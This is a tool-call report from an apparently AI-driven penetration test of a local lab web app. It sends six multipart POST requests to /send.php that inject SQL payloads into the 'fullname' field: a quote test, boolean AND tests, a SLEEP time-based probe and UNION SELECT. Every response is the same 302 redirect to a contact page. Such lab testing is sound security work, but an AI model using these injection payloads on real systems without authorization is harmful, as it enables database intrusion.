# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Call ID**: 3N5Ntcy2UMyQ4zLmjmmJspcXLMK
- **Identifier**: probe_multipart_form

## Parameters

### Parsed Parameters (YAML)

``````````yaml
concurrent: 1
delay-seconds: 0
form: {}
fuzztag: true
https: auto
max-body-size: 60
max-requests: 6
method: POST
packet: "POST /send.php HTTP/1.1\r\nHost: 127.0.0.1:33084\r\nUser-Agent: Mozilla/5.0\r\nContent-Type: multipart/form-data; boundary=----X1\r\nConnection: close\r\n\r\n------X1\r\nContent-Disposition: form-data; name=\"fullname\"\r\n\r\n{{params(f)}}\r\n------X1\r\nContent-Disposition: form-data; name=\"email\"\r\n\r\ne@t.com\r\n------X1\r\nContent-Disposition: form-data; name=\"phone\"\r\n\r\n1\r\n------X1\r\nContent-Disposition: form-data; name=\"subject\"\r\n\r\ns\r\n------X1--\r\n"
query: {}
redirect-times: 0
runtime_id: 96432b6e-0f00-4fc3-a44b-60c521406c67
timeout: 25
variables:
    f:
        - a
        - a'
        - a' AND '1'='1
        - a' AND '1'='2
        - a' AND SLEEP(3)-- -
        - a' UNION SELECT 1,2,3,4-- -
``````````

## Execution Result Preview

``````````
RESULT:
{
  "filtered_count": 0,
  "items": [
    {
      "artifact_error": null,
      "body_size": 18568,
      "duration_ms": 5,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 1,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/send.php",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /send.php HTTP/1.1\r\nHost: 127.0.0.1:33084\r\nUser-Agent: Mozilla/5.0\r\nContent-Type: multipart/form-data; boundary=----X1\r\nConnection: close\r\nContent-Length: 267\r\n\r\n------X1\r\nContent-Disposition: form-data; name=\"fullname\"\r\n\r\na\r\n------X1\r\nContent-Disposition: form-data; name=\"email\"\r\n\r\ne@t.com\r\n------X1\r\nContent-Disposition: form-data; name=\"phone\"\r\n\r\n1\r\n------X1\r\nContent-Disposition: form-data; name=\"subject\"\r\n\r\ns\r\n------X1--\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 434,
      "request_truncated": false,
      "response": "HTTP/1.1 302 Found\r\nDate: Sat, 12 Dec 2026 04:59:44 GMT\r\nServer: Apache/2.4.59 (Debian)\r\nX-Powered-By: PHP/8.3.6\r\nLocation: index.html\r\nConnection: close\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 18555\r\n\r\n\n\n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\n\u003chead\u003e\n   \u003cmeta charset=\"UTF-8\" /\u003e\n   \u003cmeta http-equiv=\"X-UA-Compatible\" content=\"IE=edge\" /\u003e\n   \u003cmeta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\" /\u003e\n   \u003ctitle\u003eContact US\u003c/title\u003e\n   \u003clink rel=\"icon\" href=\"favicon.ico\"\u003e\n   \u003clink href=\"style.css\" rel=\"stylesheet\"\u003e\n\u003c/head\u003e\n\n\u003cbody x-data=\"{ page: '404', 'darkMode': true, 'stickyMenu': false, 'navigationOpen': false, 'scrollTop': false }\" x-init=\"\n         darkMode = JSON.parse(localStorage.getItem('darkMode'));\n         $watch('darkMode', value =\u003e localStorage.setItem('darkMode', JSON.stringify(value)))\" :class=\"{'b eh': darkMode === true}\"\u003e\n\n   \u003cheader class=\"g s r vd ya cj\" :class=\"{ 'hh sm _k dj bl ll' : stickyMenu }\" @scroll.window=\"stickyMenu = (window.pageYOffset \u003e 20) ? true : false\"\u003e\n      \u003cdiv class=\"bb ze ki xn 2xl:ud-px-0 oo wf yf i\"\u003e\n         \u003cdiv class=\"vd to/4 tc wf yf\"\u003e\n            \u003ca href=\"index.html\"\u003e\n               \u003cimg class=\"om\" src=\"images/logo-light.svg\" alt=\"Logo Light\" /\u003e\n               \u003cimg class=\"xc nm\" src=\"images/logo-dark.svg\" alt=\"Logo Dark\" /\u003e\n            \u003c/a\u003e\n\n            \u003cbutton class=\"po rc\" @click=\"navigationOpen = !navigationOpen\"\u003e\n               \u003cspan class=\"rc i pf re pd\"\u003e\n                  \u003cspan class=\"du-block h q vd yc\"\u003e\n                     \u003cspan class=\"rc i r s eh um tg te rd eb ml jl dl\" :class=\"{ 'ue el': !navigationOpen }\"\u003e\u003c/span\u003e\n                     \u003cspan class=\"rc i r s eh um tg te rd eb ml jl fl\" :class=\"{ 'ue qr': !navigationOpen }\"\u003e\u003c/span\u003e\n                     \u003cspan class=\"rc i r s eh um tg te rd eb ml jl gl\" :class=\"{ 'ue hl': !navigationOpen }\"\u003e\u003c/span\u003e\n                  \u003c/span\u003e\n                  \u003cspan class=\"du-block h q vd yc lf\"\u003e\n                     \u003cspan class=\"rc eh um tg ml jl el h na r ve yc\" :class=\"{ 'sd dl': !navigationOpen }\"\u003e\u003c/span\u003e\n                     \u003cspan class=\"rc eh um tg ml jl qr h s pa vd rd\" :class=\"{ 'sd rr': !navigationOpen }\"\u003e\u003c/span\u003e\n                  \u003c/span\u003e\n               \u003c/span\u003e\n            \u003c/button\u003e\n\n         \u003c/div\u003e\n         \u003cdiv class=\"vd wo/4 sd qo f ho oo wf yf\" :class=\"{ 'd hh rm sr td ud qg ug jc yh': navigationOpen }\"\u003e\n            \u003cnav\u003e\n               \u003cul class=\"tc _o sf yo cg ep\"\u003e\n                  \u003cli\u003e\u003ca href=\"index.html\" class=\"xl\" :class=\"{ 'mk': page === 'home' }\"\u003eHome\u003c/a\u003e\u003c/li\u003e\n                  \u003cli\u003e\u003ca href=\"index.html#features\" class=\"xl\"\u003eFeatures\u003c/a\u003e\u003c/li\u003e\n                  \u003cli\u003e\u003ca href=\"index.html#support\" class=\"xl\"\u003eSupport\u003c/a\u003e\u003c/li\u003e\n               \u003c/ul\u003e\n            \u003c/nav\u003e\n            \u003cdiv class=\"tc wf ig pb no\"\u003e\n               \u003cdiv class=\"pc h io pa ra\" :class=\"navigationOpen ? '!-ud-visible' : 'd'\"\u003e\n                  \u003clabel class=\"rc ab i\"\u003e\n                     \u003cinput type=\"checkbox\" :value=\"darkMode\" @change=\"darkMode = !darkMode\" class=\"pf vd yc uk h r za ab\" /\u003e\n\n                     \u003csvg :class=\"{ 'wn' : page === 'home', 'xh' : page === 'home' \u0026\u0026 stickyMenu }\" class=\"th om\" width=\"25\" height=\"25\" viewBox=\"0 0 25 25\" fill=\"none\" xmlns=\"http://www.w3.org/2000/svg\"\u003e\n                        \u003cpath d=\"M12.0908 18.6363C10.3549 18.6363 8.69 17.9467 7.46249 16.7192C6.23497 15.4916 5.54537 13.8268 5.54537 12.0908C5.54537 10.3549 6.23497 8.69 7.46249 7.46249C8.69 6.23497 10.3549 5.54537 12.0908 5.54537C13.8268 5.54537 15.4916 6.23497 16.7192 7.46249C17.9467 8.69 18.6363 10.3549 18.6363 12.0908C18.6363 13.8268 17.9467 15.4916 16.7192 16.7192C15.4916 17.9467 13.8268 18.6363 12.0908 18.6363ZM12.0908 16.4545C13.2481 16.4545 14.358 15.9947 15.1764 15.1764C15.9947 14.358 16.4545 13.2481 16.4545 12.0908C16.4545 10.9335 15.9947 9.8236 15.1764 9.00526C14.358 8.18692 13.2481 7.72718 12.0908 7.72718C10.9335 7.72718 9.8236 8.18692 9.00526 9.00526C8.18692 9.8236 7.72718 10.9335 7.72718 12.0908C7.72718 13.2481 8.18692 14.358 9.00526 15.1764C9.8236 15.9947 10.9335 16.4545 12.0908 16.4545ZM10.9999 0.0908203H13.1817V3.36355H10.9999V0.0908203ZM10.9999 20.8181H13.1817V24.0908H10.9999V20.8181ZM2.83446 4.377L4.377 2.83446L6.69082 5.14828L5.14828 6.69082L2.83446 4.37809V4.377ZM17.4908 19.0334L19.0334 17.4908L21.3472 19.8046L19.8046 21.3472L17.4908 19.0334ZM19.8046 2.83337L21.3472 4.377L19.0334 6.69082L17.4908 5.14828L19.8046 2.83446V2.83337ZM5.14828 17.4908L6.69082 19.0334L4.377 21.3472L2.83446 19.8046L5.14828 17.4908ZM24.0908 10.9999V13.1817H20.8181V10.9999H24.0908ZM3.36355 10.9999V13.1817H0.0908203V10.9999H3.36355Z\" fill /\u003e\n                     \u003c/svg\u003e\n\n                     \u003cimg class=\"xc nm\" src=\"images/icon-moon.svg\" alt=\"Moon\" /\u003e\n                  \u003c/label\u003e\n               \u003c/div\u003e\n               \u003ca href=\"signin.html\" :class=\"{ 'nk yl' : page === 'home', 'ok' : page === 'home' \u0026\u0026 stickyMenu }\" class=\"ek pk xl\"\u003eSign In\u003c/a\u003e\n               \u003ca href=\"signup.html\" :class=\"{ 'hh/[0.15]' : page === 'home', 'sh' : page === 'home' \u0026\u0026 stickyMenu }\" class=\"lk gh dk rg tc wf xf _l gi hi\"\u003eSign Up\u003c/a\u003e\n            \u003c/div\u003e\n         \u003c/div\u003e\n      \u003c/div\u003e\n   \u003c/head",
      "response_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261212-125041_pid1454060/temp/http-response-1139770137.txt",
      "response_preview": "HTTP/1.1 302 Found\r\nDate: Sat, 12 Dec 2026 04:59:44 GMT\r\nSer",
      "response_received": true,
      "response_size": 18775,
      "response_truncated": true,
      "status_code": 302,
      "transport_error": null,
      "url": "http://127.0.0.1:33084/send.php"
    },
    {
      "artifact_error": null,
      "body_size": 18568,
      "duration_ms": 7,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 2,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/send.php",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /send.php HTTP/1.1\r\nHost: 127.0.0.1:33084\r\nUser-Agent: Mozilla/5.0\r\nContent-Type: multipart/form-data; boundary=----X1\r\nConnection: close\r\nContent-Length: 268\r\n\r\n------X1\r\nContent-Disposition: form-data; name=\"fullname\"\r\n\r\na'\r\n------X1\r\nContent-Disposition: form-data; name=\"email\"\r\n\r\ne@t.com\r\n------X1\r\nContent-Disposition: form-data; name=\"phone\"\r\n\r\n1\r\n------X1\r\nContent-Disposition: form-data; name=\"subject\"\r\n\r\ns\r\n------X1--\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 435,
      "request_truncated": false,
      "response": "HTTP/1.1 302 Found\r\nDate: Sat, 12 Dec 2026 04:59:44 GMT\r\nServer: Apache/2.4.59 (Debian)\r\nX-Powered-By: PHP/8.3.6\r\nLocation: index.html\r\nConnection: close\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 18555\r\n\r\n\n\n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\n\u003chead\u003e\n   \u003cmeta charset=\"UTF-8\" /\u003e\n   \u003cmeta http-equiv=\"X-UA-Compatible\" content=\"IE=edge\" /\u003e\n   \u003cmeta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\" /\u003e\n   \u003ctitle\u003eContact US\u003c/title\u003e\n   \u003clink rel=\"icon\" href=\"favicon.ico\"\u003e\n   \u003clink href=\"style.css\" rel=\"stylesheet\"\u003e\n\u003c/head\u003e\n\n\u003cbody x-data=\"{ page: '404', 'darkMode': true, 'stickyMenu': false, 'navigationOpen': false, 'scrollTop': false }\" x-init=\"\n         darkMode = JSON.parse(localStorage.getItem('darkMode'));\n         $watch('darkMode', value =\u003e localStorage.setItem('darkMode', JSON.stringify(value)))\" :class=\"{'b eh': darkMode === true}\"\u003e\n\n   \u003cheader class=\"g s r vd ya cj\" :class=\"{ 'hh sm _k dj bl ll' : stickyMenu }\" @scroll.window=\"stickyMenu = (window.pageYOffset \u003e 20) ? true : false\"\u003e\n      \u003cdiv class=\"bb ze ki xn 2xl:ud-px-0 oo wf yf i\"\u003e\n         \u003cdiv class=\"vd to/4 tc wf yf\"\u003e\n            \u003ca href=\"index.html\"\u003e\n               \u003cimg class=\"om\" src=\"images/logo-light.svg\" alt=\"Logo Light\" /\u003e\n               \u003cimg class=\"xc nm\" src=\"images/logo-dark.svg\" alt=\"Logo Dark\" /\u003e\n            \u003c/a\u003e\n\n            \u003cbutton class=\"po rc\" @click=\"navigationOpen = !navigationOpen\"\u003e\n               \u003cspan class=\"rc i pf re pd\"\u003e\n                  \u003cspan class=\"du-block h q vd yc\"\u003e\n                     \u003cspan class=\"rc i r s eh um tg te rd eb ml jl dl\" :class=\"{ 'ue el': !navigationOpen }\"\u003e\u003c/span\u003e\n                     \u003cspan class=\"rc i r s eh um tg te rd eb ml jl fl\" :class=\"{ 'ue qr': !navigationOpen }\"\u003e\u003c/span\u003e\n                     \u003cspan class=\"rc i r s eh um tg te rd eb ml jl gl\" :class=\"{ 'ue hl': !navigationOpen }\"\u003e\u003c/span\u003e\n                  \u003c/span\u003e\n                  \u003cspan class=\"du-block h q vd yc lf\"\u003e\n                     \u003cspan class=\"rc eh um tg ml jl el h na r ve yc\" :class=\"{ 'sd dl': !navigationOpen }\"\u003e\u003c/span\u003e\n                     \u003cspan class=\"rc eh um tg ml jl qr h s pa vd rd\" :class=\"{ 'sd rr': !navigationOpen }\"\u003e\u003c/span\u003e\n                  \u003c/span\u003e\n               \u003c/span\u003e\n            \u003c/button\u003e\n\n         \u003c/div\u003e\n         \u003cdiv class=\"vd wo/4 sd qo f ho oo wf yf\" :class=\"{ 'd hh rm sr td ud qg ug jc yh': navigationOpen }\"\u003e\n            \u003cnav\u003e\n               \u003cul class=\"tc _o sf yo cg ep\"\u003e\n                  \u003cli\u003e\u003ca href=\"index.html\" class=\"xl\" :class=\"{ 'mk': page === 'home' }\"\u003eHome\u003c/a\u003e\u003c/li\u003e\n                  \u003cli\u003e\u003ca href=\"index.html#features\" class=\"xl\"\u003eFeatures\u003c/a\u003e\u003c/li\u003e\n                  \u003cli\u003e\u003ca href=\"index.html#support\" class=\"xl\"\u003eSupport\u003c/a\u003e\u003c/li\u003e\n               \u003c/ul\u003e\n            \u003c/nav\u003e\n            \u003cdiv class=\"tc wf ig pb no\"\u003e\n               \u003cdiv class=\"pc h io pa ra\" :class=\"navigationOpen ? '!-ud-visible' : 'd'\"\u003e\n                  \u003clabel class=\"rc ab i\"\u003e\n                     \u003cinput type=\"checkbox\" :value=\"darkMode\" @change=\"darkMode = !darkMode\" class=\"pf vd yc uk h r za ab\" /\u003e\n\n                     \u003csvg :class=\"{ 'wn' : page === 'home', 'xh' : page === 'home' \u0026\u0026 stickyMenu }\" class=\"th om\" width=\"25\" height=\"25\" viewBox=\"0 0 25 25\" fill=\"none\" xmlns=\"http://www.w3.org/2000/svg\"\u003e\n                        \u003cpath d=\"M12.0908 18.6363C10.3549 18.6363 8.69 17.9467 7.46249 16.7192C6.23497 15.4916 5.54537 13.8268 5.54537 12.0908C5.54537 10.3549 6.23497 8.69 7.46249 7.46249C8.69 6.23497 10.3549 5.54537 12.0908 5.54537C13.8268 5.54537 15.4916 6.23497 16.7192 7.46249C17.9467 8.69 18.6363 10.3549 18.6363 12.0908C18.6363 13.8268 17.9467 15.4916 16.7192 16.7192C15.4916 17.9467 13.8268 18.6363 12.0908 18.6363ZM12.0908 16.4545C13.2481 16.4545 14.358 15.9947 15.1764 15.1764C15.9947 14.358 16.4545 13.2481 16.4545 12.0908C16.4545 10.9335 15.9947 9.8236 15.1764 9.00526C14.358 8.18692 13.2481 7.72718 12.0908 7.72718C10.9335 7.72718 9.8236 8.18692 9.00526 9.00526C8.18692 9.8236 7.72718 10.9335 7.72718 12.0908C7.72718 13.2481 8.18692 14.358 9.00526 15.1764C9.8236 15.9947 10.9335 16.4545 12.0908 16.4545ZM10.9999 0.0908203H13.1817V3.36355H10.9999V0.0908203ZM10.9999 20.8181H13.1817V24.0908H10.9999V20.8181ZM2.83446 4.377L4.377 2.83446L6.69082 5.14828L5.14828 6.69082L2.83446 4.37809V4.377ZM17.4908 19.0334L19.0334 17.4908L21.3472 19.8046L19.8046 21.3472L17.4908 19.0334ZM19.8046 2.83337L21.3472 4.377L19.0334 6.69082L17.4908 5.14828L19.8046 2.83446V2.83337ZM5.14828 17.4908L6.69082 19.0334L4.377 21.3472L2.83446 19.8046L5.14828 17.4908ZM24.0908 10.9999V13.1817H20.8181V10.9999H24.0908ZM3.36355 10.9999V13.1817H0.0908203V10.9999H3.36355Z\" fill /\u003e\n                     \u003c/svg\u003e\n\n                     \u003cimg class=\"xc nm\" src=\"images/icon-moon.svg\" alt=\"Moon\" /\u003e\n                  \u003c/label\u003e\n               \u003c/div\u003e\n               \u003ca href=\"signin.html\" :class=\"{ 'nk yl' : page === 'home', 'ok' : page === 'home' \u0026\u0026 stickyMenu }\" class=\"ek pk xl\"\u003eSign In\u003c/a\u003e\n               \u003ca href=\"signup.html\" :class=\"{ 'hh/[0.15]' : page === 'home', 'sh' : page === 'home' \u0026\u0026 stickyMenu }\" class=\"lk gh dk rg tc wf xf _l gi hi\"\u003eSign Up\u003c/a\u003e\n            \u003c/div\u003e\n         \u003c/div\u003e\n      \u003c/div\u003e\n   \u003c/head",
      "response_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261212-125041_pid1454060/temp/http-response-974681994.txt",
      "response_preview": "HTTP/1.1 302 Found\r\nDate: Sat, 12 Dec 2026 04:59:44 GMT\r\nSer",
      "response_received": true,
      "response_size": 18775,
      "response_truncated": true,
      "status_code": 302,
      "transport_error": null,
      "url": "http://127.0.0.1:33084/send.php"
    },
    {
      "artifact_error": null,
      "body_size": 18568,
      "duration_ms": 6,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 3,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/send.php",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "

... [truncated 10001 tokens, 53407 bytes and 478 lines from the middle; inspect artifacts (see ARTIFACT: paths)] ...

35 7.72718 12.0908C7.72718 13.2481 8.18692 14.358 9.00526 15.1764C9.8236 15.9947 10.9335 16.4545 12.0908 16.4545ZM10.9999 0.0908203H13.1817V3.36355H10.9999V0.0908203ZM10.9999 20.8181H13.1817V24.0908H10.9999V20.8181ZM2.83446 4.377L4.377 2.83446L6.69082 5.14828L5.14828 6.69082L2.83446 4.37809V4.377ZM17.4908 19.0334L19.0334 17.4908L21.3472 19.8046L19.8046 21.3472L17.4908 19.0334ZM19.8046 2.83337L21.3472 4.377L19.0334 6.69082L17.4908 5.14828L19.8046 2.83446V2.83337ZM5.14828 17.4908L6.69082 19.0334L4.377 21.3472L2.83446 19.8046L5.14828 17.4908ZM24.0908 10.9999V13.1817H20.8181V10.9999H24.0908ZM3.36355 10.9999V13.1817H0.0908203V10.9999H3.36355Z\" fill /\u003e\n                     \u003c/svg\u003e\n\n                     \u003cimg class=\"xc nm\" src=\"images/icon-moon.svg\" alt=\"Moon\" /\u003e\n                  \u003c/label\u003e\n               \u003c/div\u003e\n               \u003ca href=\"signin.html\" :class=\"{ 'nk yl' : page === 'home', 'ok' : page === 'home' \u0026\u0026 stickyMenu }\" class=\"ek pk xl\"\u003eSign In\u003c/a\u003e\n               \u003ca href=\"signup.html\" :class=\"{ 'hh/[0.15]' : page === 'home', 'sh' : page === 'home' \u0026\u0026 stickyMenu }\" class=\"lk gh dk rg tc wf xf _l gi hi\"\u003eSign Up\u003c/a\u003e\n            \u003c/div\u003e\n         \u003c/div\u003e\n      \u003c/div\u003e\n   \u003c/head",
      "response_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261212-125041_pid1454060/temp/http-response-1863144439.txt",
      "response_preview": "HTTP/1.1 302 Found\r\nDate: Sat, 12 Dec 2026 04:59:44 GMT\r\nSer",
      "response_received": true,
      "response_size": 18775,
      "response_truncated": true,
      "status_code": 302,
      "transport_error": null,
      "url": "http://127.0.0.1:33084/send.php"
    },
    {
      "artifact_error": null,
      "body_size": 18568,
      "duration_ms": 11,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 6,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/send.php",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /send.php HTTP/1.1\r\nHost: 127.0.0.1:33084\r\nUser-Agent: Mozilla/5.0\r\nContent-Type: multipart/form-data; boundary=----X1\r\nConnection: close\r\nContent-Length: 293\r\n\r\n------X1\r\nContent-Disposition: form-data; name=\"fullname\"\r\n\r\na' UNION SELECT 1,2,3,4-- -\r\n------X1\r\nContent-Disposition: form-data; name=\"email\"\r\n\r\ne@t.com\r\n------X1\r\nContent-Disposition: form-data; name=\"phone\"\r\n\r\n1\r\n------X1\r\nContent-Disposition: form-data; name=\"subject\"\r\n\r\ns\r\n------X1--\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 460,
      "request_truncated": false,
      "response": "HTTP/1.1 302 Found\r\nDate: Sat, 12 Dec 2026 04:59:44 GMT\r\nServer: Apache/2.4.59 (Debian)\r\nX-Powered-By: PHP/8.3.6\r\nLocation: index.html\r\nConnection: close\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 18555\r\n\r\n\n\n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\n\u003chead\u003e\n   \u003cmeta charset=\"UTF-8\" /\u003e\n   \u003cmeta http-equiv=\"X-UA-Compatible\" content=\"IE=edge\" /\u003e\n   \u003cmeta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\" /\u003e\n   \u003ctitle\u003eContact US\u003c/title\u003e\n   \u003clink rel=\"icon\" href=\"favicon.ico\"\u003e\n   \u003clink href=\"style.css\" rel=\"stylesheet\"\u003e\n\u003c/head\u003e\n\n\u003cbody x-data=\"{ page: '404', 'darkMode': true, 'stickyMenu': false, 'navigationOpen': false, 'scrollTop': false }\" x-init=\"\n         darkMode = JSON.parse(localStorage.getItem('darkMode'));\n         $watch('darkMode', value =\u003e localStorage.setItem('darkMode', JSON.stringify(value)))\" :class=\"{'b eh': darkMode === true}\"\u003e\n\n   \u003cheader class=\"g s r vd ya cj\" :class=\"{ 'hh sm _k dj bl ll' : stickyMenu }\" @scroll.window=\"stickyMenu = (window.pageYOffset \u003e 20) ? true : false\"\u003e\n      \u003cdiv class=\"bb ze ki xn 2xl:ud-px-0 oo wf yf i\"\u003e\n         \u003cdiv class=\"vd to/4 tc wf yf\"\u003e\n            \u003ca href=\"index.html\"\u003e\n               \u003cimg class=\"om\" src=\"images/logo-light.svg\" alt=\"Logo Light\" /\u003e\n               \u003cimg class=\"xc nm\" src=\"images/logo-dark.svg\" alt=\"Logo Dark\" /\u003e\n            \u003c/a\u003e\n\n            \u003cbutton class=\"po rc\" @click=\"navigationOpen = !navigationOpen\"\u003e\n               \u003cspan class=\"rc i pf re pd\"\u003e\n                  \u003cspan class=\"du-block h q vd yc\"\u003e\n                     \u003cspan class=\"rc i r s eh um tg te rd eb ml jl dl\" :class=\"{ 'ue el': !navigationOpen }\"\u003e\u003c/span\u003e\n                     \u003cspan class=\"rc i r s eh um tg te rd eb ml jl fl\" :class=\"{ 'ue qr': !navigationOpen }\"\u003e\u003c/span\u003e\n                     \u003cspan class=\"rc i r s eh um tg te rd eb ml jl gl\" :class=\"{ 'ue hl': !navigationOpen }\"\u003e\u003c/span\u003e\n                  \u003c/span\u003e\n                  \u003cspan class=\"du-block h q vd yc lf\"\u003e\n                     \u003cspan class=\"rc eh um tg ml jl el h na r ve yc\" :class=\"{ 'sd dl': !navigationOpen }\"\u003e\u003c/span\u003e\n                     \u003cspan class=\"rc eh um tg ml jl qr h s pa vd rd\" :class=\"{ 'sd rr': !navigationOpen }\"\u003e\u003c/span\u003e\n                  \u003c/span\u003e\n               \u003c/span\u003e\n            \u003c/button\u003e\n\n         \u003c/div\u003e\n         \u003cdiv class=\"vd wo/4 sd qo f ho oo wf yf\" :class=\"{ 'd hh rm sr td ud qg ug jc yh': navigationOpen }\"\u003e\n            \u003cnav\u003e\n               \u003cul class=\"tc _o sf yo cg ep\"\u003e\n                  \u003cli\u003e\u003ca href=\"index.html\" class=\"xl\" :class=\"{ 'mk': page === 'home' }\"\u003eHome\u003c/a\u003e\u003c/li\u003e\n                  \u003cli\u003e\u003ca href=\"index.html#features\" class=\"xl\"\u003eFeatures\u003c/a\u003e\u003c/li\u003e\n                  \u003cli\u003e\u003ca href=\"index.html#support\" class=\"xl\"\u003eSupport\u003c/a\u003e\u003c/li\u003e\n               \u003c/ul\u003e\n            \u003c/nav\u003e\n            \u003cdiv class=\"tc wf ig pb no\"\u003e\n               \u003cdiv class=\"pc h io pa ra\" :class=\"navigationOpen ? '!-ud-visible' : 'd'\"\u003e\n                  \u003clabel class=\"rc ab i\"\u003e\n                     \u003cinput type=\"checkbox\" :value=\"darkMode\" @change=\"darkMode = !darkMode\" class=\"pf vd yc uk h r za ab\" /\u003e\n\n                     \u003csvg :class=\"{ 'wn' : page === 'home', 'xh' : page === 'home' \u0026\u0026 stickyMenu }\" class=\"th om\" width=\"25\" height=\"25\" viewBox=\"0 0 25 25\" fill=\"none\" xmlns=\"http://www.w3.org/2000/svg\"\u003e\n                        \u003cpath d=\"M12.0908 18.6363C10.3549 18.6363 8.69 17.9467 7.46249 16.7192C6.23497 15.4916 5.54537 13.8268 5.54537 12.0908C5.54537 10.3549 6.23497 8.69 7.46249 7.46249C8.69 6.23497 10.3549 5.54537 12.0908 5.54537C13.8268 5.54537 15.4916 6.23497 16.7192 7.46249C17.9467 8.69 18.6363 10.3549 18.6363 12.0908C18.6363 13.8268 17.9467 15.4916 16.7192 16.7192C15.4916 17.9467 13.8268 18.6363 12.0908 18.6363ZM12.0908 16.4545C13.2481 16.4545 14.358 15.9947 15.1764 15.1764C15.9947 14.358 16.4545 13.2481 16.4545 12.0908C16.4545 10.9335 15.9947 9.8236 15.1764 9.00526C14.358 8.18692 13.2481 7.72718 12.0908 7.72718C10.9335 7.72718 9.8236 8.18692 9.00526 9.00526C8.18692 9.8236 7.72718 10.9335 7.72718 12.0908C7.72718 13.2481 8.18692 14.358 9.00526 15.1764C9.8236 15.9947 10.9335 16.4545 12.0908 16.4545ZM10.9999 0.0908203H13.1817V3.36355H10.9999V0.0908203ZM10.9999 20.8181H13.1817V24.0908H10.9999V20.8181ZM2.83446 4.377L4.377 2.83446L6.69082 5.14828L5.14828 6.69082L2.83446 4.37809V4.377ZM17.4908 19.0334L19.0334 17.4908L21.3472 19.8046L19.8046 21.3472L17.4908 19.0334ZM19.8046 2.83337L21.3472 4.377L19.0334 6.69082L17.4908 5.14828L19.8046 2.83446V2.83337ZM5.14828 17.4908L6.69082 19.0334L4.377 21.3472L2.83446 19.8046L5.14828 17.4908ZM24.0908 10.9999V13.1817H20.8181V10.9999H24.0908ZM3.36355 10.9999V13.1817H0.0908203V10.9999H3.36355Z\" fill /\u003e\n                     \u003c/svg\u003e\n\n                     \u003cimg class=\"xc nm\" src=\"images/icon-moon.svg\" alt=\"Moon\" /\u003e\n                  \u003c/label\u003e\n               \u003c/div\u003e\n               \u003ca href=\"signin.html\" :class=\"{ 'nk yl' : page === 'home', 'ok' : page === 'home' \u0026\u0026 stickyMenu }\" class=\"ek pk xl\"\u003eSign In\u003c/a\u003e\n               \u003ca href=\"signup.html\" :class=\"{ 'hh/[0.15]' : page === 'home', 'sh' : page === 'home' \u0026\u0026 stickyMenu }\" class=\"lk gh dk rg tc wf xf _l gi hi\"\u003eSign Up\u003c/a\u003e\n            \u003c/div\u003e\n         \u003c/div\u003e\n      \u003c/div\u003e\n   \u003c/head",
      "response_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261212-125041_pid1454060/temp/http-response-532845658.txt",
      "response_preview": "HTTP/1.1 302 Found\r\nDate: Sat, 12 Dec 2026 04:59:44 GMT\r\nSer",
      "response_received": true,
      "response_size": 18775,
      "response_truncated": true,
      "status_code": 302,
      "transport_error": null,
      "url": "http://127.0.0.1:33084/send.php"
    }
  ],
  "mode": "multi",
  "output_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261212-125041_pid1454060/temp/http-results-1898918209.txt",
  "request_completed_count": 6,
  "request_count": 6,
  "request_sent_count": 6,
  "response_received_count": 6,
  "status_code_distribution": {
    "302": 6
  },
  "transport_error_count": 0
}

OBSERVATIONS:
[info] === HTTP FuzzTag multi-packet test: 6 requests, concurrent=1 ===
[info] [1/6] http://127.0.0.1:33084/send.php -> status=302, body=18568 bytes, duration=5ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [2/6] http://127.0.0.1:33084/send.php -> status=302, body=18568 bytes, duration=7ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [3/6] http://127.0.0.1:33084/send.php -> status=302, body=18568 bytes, duration=6ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [4/6] http://127.0.0.1:33084/send.php -> status=302, body=18568 bytes, duration=6ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [5/6] http://127.0.0.1:33084/send.php -> status=302, body=18568 bytes, duration=7ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [6/6] http://127.0.0.1:33084/send.php -> status=302, body=18568 bytes, duration=11ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] Results saved to: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261212-125041_pid1454060/temp/http-results-1898918209.txt
[info] === Batch Request Summary ===
